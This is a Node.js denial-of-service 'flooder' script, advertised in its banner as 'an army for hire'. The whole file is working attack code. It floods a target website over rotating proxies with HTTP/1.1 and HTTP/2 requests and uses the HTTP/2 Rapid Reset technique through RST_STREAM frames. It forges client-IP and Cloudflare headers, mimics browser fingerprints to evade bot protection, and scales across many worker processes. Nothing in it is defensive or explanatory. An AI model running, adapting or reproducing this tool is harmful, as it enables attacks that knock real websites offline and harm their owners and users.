const net = require("net");
const tls = require("tls");
const HPACK = require("hpack");
const cluster = require("cluster");
const fs = require("fs");
const os = require("os");
const crypto = require("crypto");
const colors = require("colors");
const https = require("https");
const path = require("path");
// const { trackClientHellos, readTlsClientHello } = require('read-tls-client-hello');

// const proxyChain = require('proxy-chain');
require("events").EventEmitter.defaultMaxListeners = Number.MAX_VALUE;

process.on("uncaughtException", function (e) {
  // console.log(e)
});
process.on("unhandledRejection", function (e) {
  // console.log(e)
});

const statusesQ = [];
let statuses = {};

if (process.argv.length < 7) {
  console.clear();
  console.log(
    `\n                          ${"ATLAS API CORPORATION".red.bold} ${
      "|".bold
    } ${"an army for hire".white.bold}`
  );
  console.log(
    `\r\n                                      ${colors.bgWhite.black.italic(
      " 9 September, 2024 "
    )}\r\n`
  );
  console.log(
    colors.cyan("                                          t.me/benshii")
  );
  console.log(`
    —————————————————————————————————————————————————————————————————————————————————————————

    ${"❓".bold} ${"USAGE".bold}:

        ${
          `node flooder.js ${"[".red.bold}target${"]".red.bold} ${
            "[".red.bold
          }time${"]".red.bold} ${"[".red.bold}ratelimit${"]".red.bold} ${
            "[".red.bold
          }threads${"]".red.bold} ${"[".red.bold}proxyfile${"]".red.bold} ${
            "(".red.bold
          }options${")".red.bold}`.italic
        }
        ${
          "node flooder.js https://atlasapi.co 60 90 3 http.txt --debug true --ratelimit true"
            .italic
        }

    ${"⚙️".bold}  ${"OPTIONS".bold}:

        --debug         ${"true".green}/${"false".red}     ${
    "~".red.bold
  }     ${`Browser & flooder logs.`.italic}          [default: ${"false".red}]
        --reset         ${"true".green}/${"false".red}     ${
    "~".red.bold
  }     ${"Use Rapidreset exploit.".italic}          [default: ${"true".green}]
        --close         ${"true".green}/${"false".red}     ${
    "~".red.bold
  }     ${"Close blocked requests.".italic}          [default: ${"true".green}]

        --ratelimit     ${"true".green}/${"false".red}     ${
    "~".red.bold
  }     ${"Ratelimit handler.".italic}               [default: ${"true".green}]
        --randrate      ${"true".green}/${"false".red}     ${
    "~".red.bold
  }     ${"Random request rate.".italic}             [default: ${"false".red}]
        --randpath      ${"true".green}/${"false".red}     ${
    "~".red.bold
  }     ${"Random request path.".italic}             [default: ${"false".red}]

        --auth          ${"true".green}/${"false".red}     ${
    "~".red.bold
  }     ${"Proxy authentication.".italic}            [default: ${"false".red}]
        --proxy          ${"ip:port".cyan}       ${"~".red.bold}     ${
    "Proxy for flooder.".italic
  }               [default: ${"none".cyan}]
        --cookie        ${"cf_bfm=abc".cyan}     ${"~".red.bold}     ${
    "Use cookie header.".italic
  }               [default: ${"null".cyan}]
        --agent         ${"User-Agent".cyan}     ${"~".red.bold}     ${
    "Useragent header.".italic
  }                [default: ${"none".cyan}]

        --streams          ${"1".yellow}-${"5".yellow}         ${
    "~".red.bold
  }     ${"Number of http2 streams.".italic}         [default: ${"1".yellow}]
        --delay           ${"1".yellow}-${"100".yellow}        ${
    "~".red.bold
  }     ${"Delay between requests.".italic}          [default: ${"1".yellow}]
        --http             ${"1".yellow}/${"2".yellow}         ${
    "~".red.bold
  }     ${"Set HTTP version.".italic}                [default: ${"2".yellow}]
        --tls             ${"1".yellow}/${"2".yellow}/${"3".yellow}        ${
    "~".red.bold
  }     ${"Set TLS version.".italic}                 [default: ${"3".yellow}]
        --ram              ${"100".yellow}         ${"~".red.bold}     ${
    "RAM & CPU handler.".italic
  }               [default: ${"0".yellow}]           
    `);
  process.exit(0);
}

const target = process.argv[2];
const time = parseInt(process.argv[3]);
var ratelimit = parseInt(process.argv[4]);
const threads = parseInt(process.argv[5]);
const proxyfile = process.argv[6];

const url = new URL(target);

const raw_proxies = fs
  .readFileSync(proxyfile, "utf8")
  .replace(/\r/g, "")
  .split("\n");

function shuffle_proxies(array) {
  for (let i = array.length - 1; i > 0; i--) {
    const j = Math.floor(Math.random() * (i + 1));
    [array[i], array[j]] = [array[j], array[i]];
  }
  return array;
}

const proxies = shuffle_proxies(raw_proxies);

let proxy_db = proxies.map((proxy) => ({
  address: proxy,
  forbidden: 0,
  errors: 0,
  ratelimit: undefined,
  enabled: true,
}));

function get_option(flag) {
  const index = process.argv.indexOf(flag);
  return index !== -1 && index + 1 < process.argv.length
    ? process.argv[index + 1]
    : undefined;
}

const options = [
  { flag: "--debug", value: get_option("--debug"), default: false },
  { flag: "--reset", value: get_option("--reset"), default: true },
  { flag: "--close", value: get_option("--close"), default: true },

  { flag: "--ratelimit", value: get_option("--ratelimit"), default: true },

  { flag: "--randrate", value: get_option("--randrate"), default: false },
  { flag: "--randpath", value: get_option("--randpath"), default: false },

  { flag: "--auth", value: get_option("--auth"), default: false },
  { flag: "--cookie", value: get_option("--cookie"), default: undefined },
  { flag: "--proxy", value: get_option("--proxy"), default: undefined },
  { flag: "--agent", value: get_option("--agent"), default: undefined },

  { flag: "--streams", value: get_option("--streams"), default: 1 },
  { flag: "--delay", value: get_option("--delay"), default: 1 },
  { flag: "--http", value: get_option("--http"), default: 2 },
  { flag: "--tls", value: get_option("--tls"), default: 3 },

  { flag: "--ram", value: get_option("--ram"), default: 0 },

  { flag: "--headers", value: get_option("--headers"), default: undefined },
  { flag: "--referer", value: get_option("--referer"), default: undefined },
];

function enabled(buf) {
  var flag = `--${buf}`;
  const option = options.find((option) => option.flag === flag);
  if (option === undefined) {
    return false;
  }

  const optionValue = option.value;
  if (optionValue === undefined && option.default) {
    // console.log("returning default for option:", option);
    return option.default;
  }

  if (optionValue === "true" || optionValue === true) {
    return true;
  } else if (optionValue === "false" || optionValue === false) {
    return false;
  } else if (!isNaN(optionValue)) {
    return parseInt(optionValue);
  } else if (typeof optionValue === "string") {
    return optionValue;
  } else {
    return false;
  }
}

// var headers = enabled('headers');
var proxyOpt = enabled("proxy");
const cookies = enabled("cookie");
const user_agent = enabled("agent");
var tlsOpt = enabled("tls");
// var resetOpt = enabled('reset');
var closeOpt = enabled("close");
var ratelimitOpt = enabled("ratelimit");
var refererOpt = enabled("referer");
var delayOpt = enabled("delay");
var randrateOpt = enabled("randrate");
var randpathOpt = enabled("randpath");
var ramOpt = enabled("ram");
// var streamsOpt = enabled('streams');
// var httpOpt = enabled('http');

let hcookie = "";

if (cookies) {
  if (typeof cookies === "string") {
    hcookie = cookies;
  }
}

const PREFACE = "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n";

// var tls_version = tlsOpt === 1 ? `TLSv1.1` : tlsOpt === 2 ? `TLSv1.2` : tlsOpt === 3 ? `TLSv1.3` : 'TLSv1.2';

function encodeFrame(streamId, type, payload = "", flags = 0) {
  let frame = Buffer.alloc(9);
  frame.writeUInt32BE((payload.length << 8) | type, 0);
  frame.writeUInt8(flags, 4);
  frame.writeUInt32BE(streamId, 5);
  if (payload.length > 0) frame = Buffer.concat([frame, payload]);
  return frame;
}

function decodeFrame(data) {
  const lengthAndType = data.readUInt32BE(0);
  const length = lengthAndType >> 8;
  const type = lengthAndType & 0xff;
  const flags = data.readUint8(4);
  const streamId = data.readUInt32BE(5);
  const offset = flags & 0x20 ? 5 : 0;

  let payload = Buffer.alloc(0);

  if (length > 0) {
    payload = data.subarray(9 + offset, 9 + offset + length);

    if (payload.length + offset != length) {
      return null;
    }
  }

  return {
    streamId,
    length,
    type,
    flags,
    payload,
  };
}

function encodeRstStream(streamId, type, flags) {
  const frameHeader = Buffer.alloc(9);
  frameHeader.writeUInt32BE(4, 0);
  frameHeader.writeUInt8(type, 4);
  frameHeader.writeUInt8(flags, 5);
  frameHeader.writeUInt32BE(streamId, 5);
  const statusCode = Buffer.alloc(4).fill(0);
  return Buffer.concat([frameHeader, statusCode]);
}

function encodeSettings(settings) {
  const data = Buffer.alloc(6 * settings.length);
  for (let i = 0; i < settings.length; i++) {
    data.writeUInt16BE(settings[i][0], i * 6);
    data.writeUInt32BE(settings[i][1], i * 6 + 2);
  }
  return data;
}

function getRandomInt(min, max) {
  return Math.floor(Math.random() * (max - min + 1)) + min;
}

function ememmmmmemmeme(minLength, maxLength) {
  const characters = "abcdefghijklmnopqrstuvwxyz";
  const length =
    Math.floor(Math.random() * (maxLength - minLength + 1)) + minLength;
  let result = "";
  for (let i = 0; i < length; i++) {
    const randomIndex = Math.floor(Math.random() * characters.length);
    result += characters[randomIndex];
  }
  return result;
}

function buildRequest() {
  const browserVersion = getRandomInt(126, 129);
  var userAgent = `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${browserVersion}.0.0.0 Safari/537.36`;
  const fwfw = ["Google Chrome", "Brave"];
  const wfwf = fwfw[Math.floor(Math.random() * fwfw.length)];

  let brandValue;
  if (browserVersion === 126) {
    brandValue = `\"Not/A)Brand\";v=\"8\", \"Chromium\";v=\"${browserVersion}\", \"${wfwf}\";v=\"${browserVersion}\"`;
  } else if (browserVersion === 127) {
    brandValue = `\"Not)A;Brand\";v=\"99\", \"${wfwf}\";v=\"${browserVersion}\", \"Chromium\";v=\"${browserVersion}\"`;
  } else if (browserVersion === 128) {
    brandValue = `\"Not;A=Brand";v=\"24\", \"Chromium\";v=\"${browserVersion}\", \"${wfwf}\";v=\"${browserVersion}\"`;
  } else if (browserVersion === 129) {
    brandValue = `\"${wfwf}\";v=\"${browserVersion}\", \"Not=A?Brand\";v=\"8\", \"Chromium\";v=\"${browserVersion}\"`;
  }

  if (user_agent) {
    userAgent = user_agent;
  } else {
    userAgent = `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${browserVersion}.0.0.0 Safari/537.36`;
  }

  const isBrave = wfwf === "Brave";

  const acceptHeaderValue = isBrave
    ? "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8"
    : "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7";

  const langValue = isBrave ? "en-US,en;q=0.9" : "en-US,en;q=0.7";

  const secChUa = `${brandValue}`;

  // Tạo dữ liệu ngẫu nhiên
  const randomData = {
    randomValue: Math.random().toString(36).substring(7),
    timestamp: new Date().toISOString(),
  };

  // Chuyển đổi dữ liệu thành chuỗi JSON
  const dataString = JSON.stringify(randomData);

  // Mảng chứa các phương thức HTTP
  const methods = ["GET", "POST", "HEAD", "PUT", "PATCH", "DELETE", "OPTION"];
  const randomDomain = generateRandomDomain();
  // Chọn ngẫu nhiên một phương thức từ mảng
  const randomMethod = methods[Math.floor(Math.random() * methods.length)];

  // Thêm timestamp hoặc chuỗi ngẫu nhiên vào URL để bypass cache
  const cacheBuster = `_=${Date.now()}`; // Thêm timestamp vào URL
  const urlWithCacheBuster = new URL(url);
  urlWithCacheBuster.searchParams.append("_", Date.now()); // Thêm query parameter ngẫu nhiên
  // Hàm tạo địa chỉ IP ngẫu nhiên
  function generateRandomIP() {
    return Array.from({ length: 4 }, () =>
      Math.floor(Math.random() * 256)
    ).join(".");
  }
  // Hàm tạo domain ngẫu nhiên
  function generateRandomDomain() {
    const characters = "abcdefghijklmnopqrstuvwxyz";
    const length = 10; // Độ dài của domain
    let randomDomain = "";
    for (let i = 0; i < length; i++) {
      randomDomain += characters.charAt(
        Math.floor(Math.random() * characters.length)
      );
    }
    return `${randomDomain}.cloudflare.com`; // Thêm phần mở rộng domain
  }
  // Tạo địa chỉ IP ngẫu nhiên
  const randomIP = generateRandomIP();
  // Tạo headers
  let headers =
    `${randomMethod} ${urlWithCacheBuster.pathname}${urlWithCacheBuster.search} HTTP/1.1\r\n` +
    `Host: ${urlWithCacheBuster.hostname}\r\n` +
    "Connection: keep-alive\r\n" +
    "Cache-Control: no-store, no-cache, must-revalidate\r\n" + // Ngăn cache
    "Pragma: no-cache\r\n" + // Ngăn cache
    `sec-ch-ua: ${secChUa}\r\n` +
    "sec-ch-ua-mobile: ?0\r\n" +
    "CF-IPCountry: VN\r\n" +
    "Expires: 0\r\n" +
    `X-Forwarded-For: ${randomIP}\r\n` +
    `X-Remote-IP: ${randomIP}\r\n` +
    `X-Remote-Addr: ${randomIP}\r\n` +
    `X-Forwarded-Host: ${randomDomain}\r\n` +
    `CF-Connecting-IP: ${randomIP}\r\n` +
    `X-Client-IP: ${randomIP}\r\n` +
    `X-Host: ${randomDomain}\r\n` +
    `X-No-Cache: ${randomDomain}\r\n` +
    "Vary: Accept-Encoding, User-Agent\r\n" + // Thay đổi Vary để bypass
    'sec-ch-ua-platform: "Windows"\r\n' +
    "CF-Cache-Status: BYPASS\r\n" +
    "X-Bypass-Cache: true\r\n" +
    "Upgrade-Insecure-Requests: 1\r\n" +
    `User-Agent: ${userAgent}\r\n` +
    `Accept: ${acceptHeaderValue}\r\n` +
    "Sec-Fetch-Site: none\r\n" +
    "Sec-Fetch-Mode: navigate\r\n" +
    "Sec-Fetch-User: ?1\r\n" +
    "Sec-Fetch-Dest: document\r\n" +
    "Accept-Encoding: gzip, deflate, br, zstd\r\n" +
    `Accept-Language: ${langValue}\r\n` +
    "referer: https://www.google.com/";

  // Thêm Content-Type và Content-Length nếu phương thức là POST
  if (randomMethod === "POST") {
    headers +=
      "Content-Type: application/json\r\n" +
      `Content-Length: ${dataString.length}\r\n`;
  }

  if (hcookie) {
    headers += `Cookie: ${hcookie}\r\n`;
  }

  // Thêm dòng trống để kết thúc headers
  headers += "\r\n";

  // Nếu phương thức là POST, thêm dữ liệu vào body
  if (randomMethod === "POST") {
    headers += dataString;
  }

  // Thêm dữ liệu vào body của request
  headers += "\r\n" + dataString;

  const mmm = Buffer.from(`${headers}`, "binary");
  return mmm;
}

const http1Payload = Buffer.concat(new Array(1).fill(buildRequest()));

async function go() {
  let proxyHost, proxyPort, username, password;

  if (proxyOpt) {
    [proxyHost, proxyPort, username, password] = proxyOpt.split(":");
  } else {
    [proxyHost, proxyPort, username, password] =
      proxies[~~(Math.random() * proxies.length)].split(":");
  }
  let tlsSocket;

  if (!proxyPort || isNaN(proxyPort)) {
    await go();
    return;
  }

  const netSocket = net
    .connect(Number(proxyPort), proxyHost, () => {
      netSocket.once("data", async () => {
        tlsSocket = tls
          .connect(
            {
              socket: netSocket,
              ALPNProtocols: ["h2", "http/1.1"], //forceHttp === 1 ? ['http/1.1'] : forceHttp === 2 ? ['h2'] : forceHttp === undefined ? Math.random() >= 0.5 ? ['h2'] : ['http/1.1'] : ['h2', 'http/1.1'],
              servername: url.host,
              ciphers:
                "GREASE:TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:ECDHE-RSA-AES128-CBC-SHA:ECDHE-RSA-AES256-CBC-SHA:RSA-AES128-GCM-SHA256:RSA-AES256-GCM-SHA384:RSA-AES128-CBC-SHA:RSA-AES256-CBC-SHA",
              sigalgs:
                "ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256:ecdsa_secp384r1_sha384:rsa_pss_rsae_sha384:rsa_pkcs1_sha384:rsa_pss_rsae_sha512:rsa_pkcs1_sha512",
              ecdhCurve: "P-256:P-384:P-521",
              secureoptions:
                crypto.constants.SSL_OP_NO_RENEGOTIATION |
                crypto.constants.SSL_OP_NO_TICKET |
                crypto.constants.SSL_OP_NO_SSLv2 |
                crypto.constants.SSL_OP_NO_SSLv3 |
                crypto.constants.SSL_OP_NO_COMPRESSION |
                crypto.constants.SSL_OP_ALLOW_UNSAFE_LEGACY_RENEGOTIATION |
                crypto.constants.SSL_OP_TLSEXT_PADDING |
                crypto.constants.SSL_OP_ALL,
              secure: true,
              minVersion: "TLSv1.2",
              maxVersion: "TLSv1.3",
              session: crypto.randomBytes(64),
              rejectUnauthorized: true,
              honorCipherOrder: true,
              requestOCSP: true,
              // compression: true,
              sessionIdContext: crypto.randomBytes(16).toString("hex"),
            },
            () => {
              if (
                !tlsSocket.alpnProtocol ||
                tlsSocket.alpnProtocol == "http/1.1"
              ) {
                if (enabled("http") == 2) {
                  tlsSocket.end(() => tlsSocket.destroy());
                  return;
                }

                function doWrite() {
                  tlsSocket.write(http1Payload, (err) => {
                    if (!err) {
                      setTimeout(() => {
                        doWrite();
                      }, 99000000 / ratelimit);
                    } else {
                      tlsSocket.end(() => tlsSocket.destroy());
                    }
                  });
                }

                doWrite();

                tlsSocket.on("error", () => {
                  tlsSocket.end(() => tlsSocket.destroy());
                });
                return;
              }

              let streamId = 1;
              let streamIdReset = 1;
              let data = Buffer.alloc(0);
              let hpack = new HPACK();
              hpack.setTableSize(4096);

              const updateWindow = Buffer.alloc(4);
              updateWindow.writeUInt32BE(15663105, 0);

              const frames = [
                Buffer.from(PREFACE, "binary"),
                encodeFrame(
                  0,
                  4,
                  encodeSettings([
                    [1, 65536],
                    [2, 0],
                    [4, 6291456],
                    [6, 262144],
                  ])
                ),
                encodeFrame(0, 8, updateWindow),
              ];

              tlsSocket.on("close", () => {
                if (!statuses["CLOSE"]) statuses["CLOSE"] = 0;
                statuses["CLOSE"]++;
              });

              tlsSocket.on("data", (eventData) => {
                // console.log(eventData.toString('utf8'));
                data = Buffer.concat([data, eventData]);

                while (data.length >= 9) {
                  const frame = decodeFrame(data);
                  if (frame != null) {
                    data = data.subarray(frame.length + 9);
                    if (frame.type == 4 && frame.flags == 0) {
                      tlsSocket.write(encodeFrame(0, 4, "", 1));
                    }

                    if (frame.type == 1) {
                      const decodedHeaders = hpack.decode(frame.payload);
                      const setCookieHeaders = decodedHeaders.filter(
                        (header) => header[0].toLowerCase() === "set-cookie"
                      );
                      const cacheControlHeader = decodedHeaders.find(
                        (header) => header[0].toLowerCase() === "cache-control"
                      );
                      const statusObject = decodedHeaders.find(
                        (header) => header[0] === ":status"
                      );
                      const status = statusObject ? statusObject[1] : null;
                      const cfMitigatedHeader = decodedHeaders.find(
                        (x) => x[0] === "cf-mitigated"
                      );
                      const retryAfterHeader = decodedHeaders.find(
                        (x) => x[0] === "retry-after"
                      );

                      // if (parsedCookies) {
                      //     if (setCookieHeaders && setCookieHeaders.length > 0) {
                      //         let formattedCookies = setCookieHeaders
                      //             .map(cookie => cookie[1].split(';')[0].trim())
                      //             .join(';');
                      //         cookiesToInclude = formattedCookies;
                      //     }
                      // }

                      if (
                        ratelimitOpt &&
                        retryAfterHeader &&
                        retryAfterHeader[1]
                      ) {
                        // console.log("general ratelimit for:", retryAfterHeader[1]);
                        // console.log(`Status: ${status}, Ratelimited: ${proxyHost}:${proxyPort}, duration: ${retryAfterHeader}`);
                        tlsSocket.end(() => tlsSocket.destroy());
                        return;
                      }

                      if (closeOpt) {
                        if (
                          cacheControlHeader &&
                          cacheControlHeader[1]
                            .toLowerCase()
                            .includes("max-age=15")
                        ) {
                          tlsSocket.end(() => tlsSocket.destroy());
                          return;
                        }

                        if (
                          cfMitigatedHeader &&
                          cfMitigatedHeader[1] === "challenge"
                        ) {
                          tlsSocket.end(() => tlsSocket.destroy());
                          return;
                        }

                        if (status) {
                          if (
                            ["403", "400", "429", "408", "401"].includes(status)
                          ) {
                            tlsSocket.end(() => tlsSocket.destroy());
                            return;
                          }
                        }
                      }

                      if (!statuses[status]) {
                        statuses[status] = 0;
                      }

                      statuses[status]++;
                    }

                    if (frame.type == 7 || frame.type == 5) {
                      if (frame.type == 7) {
                        if (enabled("debug")) {
                          if (!statuses["GOAWAY"]) statuses["GOAWAY"] = 0;
                          statuses["GOAWAY"]++;
                          tlsSocket.write(encodeRstStream(0, 3, 0));
                          tlsSocket.end();
                        }
                      }

                      tlsSocket.write(encodeRstStream(0, 3, 0));
                      tlsSocket.end(() => tlsSocket.destroy());
                    }
                  } else {
                    break;
                  }
                }
              });

              tlsSocket.write(Buffer.concat(frames));
              let rate;
              const delay = (ms) =>
                new Promise((resolve) => setTimeout(resolve, ms));
              async function doWrite() {
                if (tlsSocket.destroyed) return;

                if (randrateOpt) {
                  rate = getRandomInt(100000, 12800000);
                } else {
                  rate = ratelimit;
                }

                const interval = 900000 / rate;
                let lastRequestTime = process.hrtime.bigint();

                async function sendRequest() {
                  const browserVersion = getRandomInt(126, 129);
                  let userAgent = `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${browserVersion}.0.0.0 Safari/537.36`;
                  const fwfw = ["Google Chrome", "Brave", "Microsoft Edge"];
                  const wfwf = fwfw[Math.floor(Math.random() * fwfw.length)];
                  const ref = ["same-site", "same-origin", "cross-site"];
                  const ref1 = ref[Math.floor(Math.random() * ref.length)];
                  const allah = [
                    "application/x-www-form-urlencoded; charset=UTF-8",
                    "application/x-www-form-urlencoded",
                    "text/html; charset=utf-8",
                    "application/json",
                    "text/plain",
                  ];
                  const allah1 =
                    allah[Math.floor(Math.random() * allah.length)];

                  let brandValue;
                  if (browserVersion === 126) {
                    brandValue = `"Not/A)Brand";v="8", "Chromium";v="${browserVersion}", "${wfwf}";v="${browserVersion}"`;
                  } else if (browserVersion === 127) {
                    brandValue = `"Not)A;Brand";v="99", "${wfwf}";v="${browserVersion}", "Chromium";v="${browserVersion}"`;
                  } else if (browserVersion === 128) {
                    brandValue = `"Not;A=Brand";v="24", "Chromium";v="${browserVersion}", "${wfwf}";v="${browserVersion}"`;
                  } else if (browserVersion === 129) {
                    brandValue = `"${wfwf}";v="${browserVersion}", "Not=A?Brand";v="8", "Chromium";v="${browserVersion}"`;
                  }

                  if (user_agent) {
                    userAgent = user_agent;
                  }

                  const isBrave = wfwf === "Brave";

                  const acceptHeaderValue = isBrave
                    ? "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8"
                    : "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7";

                  const langValue = isBrave
                    ? "en-US,en;q=0.9"
                    : "en-US,en;q=0.7";

                  const secGpcValue = isBrave ? "1" : undefined;

                  const secChUa = `${brandValue}`;
                  const currentRefererValue =
                    refererOpt === "rand"
                      ? "https://" + ememmmmmemmeme(6, 6) + ".net"
                      : refererOpt;

                  const reqmethod = "GET";

                  const headers = Object.entries({
                    ":method": reqmethod,
                    ":authority": url.hostname,
                    ":scheme": "https",
                    ":path": randpath() || url.pathname,
                  }).concat(
                    Object.entries({
                      "cache-control":
                        Math.random() < 0.48 ? "no-cache" : "max-age=0",
                      ...(reqmethod === "POST" && { "content-length": "0" }),
                      ...(reqmethod === "POST" && { "content-type": allah1 }),
                      "sec-ch-ua": secChUa,
                      "sec-ch-ua-mobile": "?0",
                      "sec-ch-ua-platform": `"Windows"`,
                      "upgrade-insecure-requests": "1",
                      "user-agent": userAgent,
                      accept: reqmethod === "POST" ? "*/*" : acceptHeaderValue,
                      ...(secGpcValue && { "sec-gpc": secGpcValue }),
                      "sec-fetch-site": currentRefererValue ? ref1 : "none",
                      "sec-fetch-mode": "navigate",
                      "sec-fetch-user": "?1",
                      "sec-fetch-dest": "document",
                      "accept-encoding": "gzip, deflate, br, zstd",
                      "accept-language": langValue,
                      priority: "u=0, i",
                      ...(hcookie && { cookie: hcookie }),
                      referer: "https://www.google.com/",
                    }).filter((a) => a[1] != null)
                  );

                  function randpath() {
                    if (randpathOpt) {
                      return url.pathname + ememmmmmemmeme(5, 5);
                    }
                  }

                  const packedHeaders = Buffer.concat([
                    Buffer.from([0x80, 0, 0, 0, 0xff]),
                    hpack.encode(headers),
                  ]);

                  tlsSocket.write(
                    Buffer.concat([
                      encodeFrame(streamId, 1, packedHeaders, 0x1 | 0x4 | 0x20),
                    ])
                  );

                  if (streamIdReset >= 5 && (streamIdReset - 5) % 10 === 0) {
                    tlsSocket.write(
                      Buffer.concat([
                        encodeFrame(
                          streamId,
                          0x3,
                          Buffer.from([0x0, 0x0, 0x8, 0x0]),
                          0x0
                        ),
                      ])
                    );
                  }

                  streamId += 2;
                  streamIdReset += 2;
                }

                async function scheduleNextRequest() {
                  const now = process.hrtime.bigint();
                  const elapsedTime = Number(now - lastRequestTime) / 1e6;
                  lastRequestTime = now;

                  await sendRequest();

                  const nextInterval = interval - elapsedTime;

                  if (nextInterval > 0) {
                    await delay(nextInterval);
                  }

                  await scheduleNextRequest();
                }

                scheduleNextRequest();
              }

              doWrite();
            }
          )
          .on("error", () => {
            tlsSocket.destroy();
          });
      });

      if (!username) {
        netSocket.write(
          `CONNECT ${url.host}:443 HTTP/1.1\r\nHost: ${url.host}:443\r\nProxy-Connection: Keep-Alive\r\n\r\n`
        );
      } else {
        const authString = Buffer.from(`${username}:${password}`).toString(
          "base64"
        );
        netSocket.write(
          `CONNECT ${url.host}:443 HTTP/1.1\r\nHost: ${url.host}:443\r\nProxy-Authorization: Basic ${authString}\r\nProxy-Connection: Keep-Alive\r\n\r\n`
        );
      }
    })
    .once("error", () => {})
    .once("close", () => {
      if (tlsSocket) {
        tlsSocket.end(() => tlsSocket.destroy());
        go();
      }
    });
}

if (cluster.isMaster) {
  const workers = {};

  Array.from({ length: threads }, (_, i) =>
    cluster.fork({ core: i % os.cpus().length })
  );

  function shutdownCluster() {
    const workerIds = Object.keys(cluster.workers);

    workerIds.forEach((id) => {
      if (cluster.workers[id]) {
        cluster.workers[id].on("exit", () => {
          if (Object.keys(cluster.workers).length === 0) {
            process.exit();
          }
        });
        cluster.workers[id].kill("SIGTERM");
      }
    });

    if (workerIds.length === 0) {
      process.exit();
    } else {
      process.exit();
    }
  }

  process.on("SIGINT", shutdownCluster);
  process.on("SIGTERM", shutdownCluster);
  process.on("SIGTSTP", () => {
    shutdownCluster();
  });

  cluster.on("exit", (worker, code, signal) => {
    if (signal !== "SIGTERM" && signal !== "SIGINT" && signal !== "SIGTSTP") {
      cluster.fork({ core: worker.id % os.cpus().length });
    }
  });

  cluster.on("message", (worker, message) => {
    workers[worker.id] = [worker, message];
  });

  if (enabled("debug")) {
    setInterval(() => {
      let statuses = {};
      for (let w in workers) {
        if (workers[w][0].state === "online") {
          for (let st of workers[w][1]) {
            for (let code in st) {
              if (!statuses[code]) statuses[code] = 0;
              statuses[code] += st[code];
            }
          }
        }
      }
      let d = new Date();
      let hours = (d.getHours() < 10 ? "0" : "") + d.getHours();
      let minutes = (d.getMinutes() < 10 ? "0" : "") + d.getMinutes();
      let seconds = (d.getSeconds() < 10 ? "0" : "") + d.getSeconds();
      if (Object.keys(statuses).length >= 1) {
        console.log(
          `(${`${hours}:${minutes}:${seconds}`.cyan}) [${
            "node/flooder".bold.magenta
          }] | ${"Status".bold}: ${JSON.stringify(statuses, null, 1)}`
        );
      }
    }, 1000);
  }

  if (ramOpt) {
    let ramLimit;
    if (!isNaN(ramOpt)) {
      ramLimit = parseInt(ramOpt);
    } else {
      ramLimit = 90;
    }

    setInterval(() => {
      const totalRAM = os.totalmem();
      const usedRAM = totalRAM - os.freemem();
      const ramPercentage = (usedRAM / totalRAM) * 100;

      if (ramPercentage >= ramLimit) {
        shutdownCluster();
      }
    }, 1000);
  }

  setTimeout(() => process.exit(1), time * 1000);
} else {
  let conns = 0;
  const maxConns = 5000; // Giảm từ 30000 xuống 5000 để tiết kiệm RAM
  const connInterval = 2; // Tăng từ 1ms lên 2ms để giảm CPU

  let i = setInterval(() => {
    if (conns < maxConns) {
      conns++;
    } else {
      clearInterval(i);
      return;
    }
    go();
  }, connInterval);

  if (enabled("debug")) {
    setInterval(() => {
      if (statusesQ.length >= 4) statusesQ.shift();
      statusesQ.push(statuses);
      statuses = {};
      if (process.connected) {
        process.send(statusesQ);
      }
    }, 250);
  }

  setTimeout(() => process.exit(1), time * 1000);

  process.on("SIGINT", cleanupAndExit);
  process.on("SIGTERM", cleanupAndExit);
  process.on("SIGTSTP", cleanupAndExit);

  function cleanupAndExit() {
    clearInterval(i);
    process.exit();
  }
}
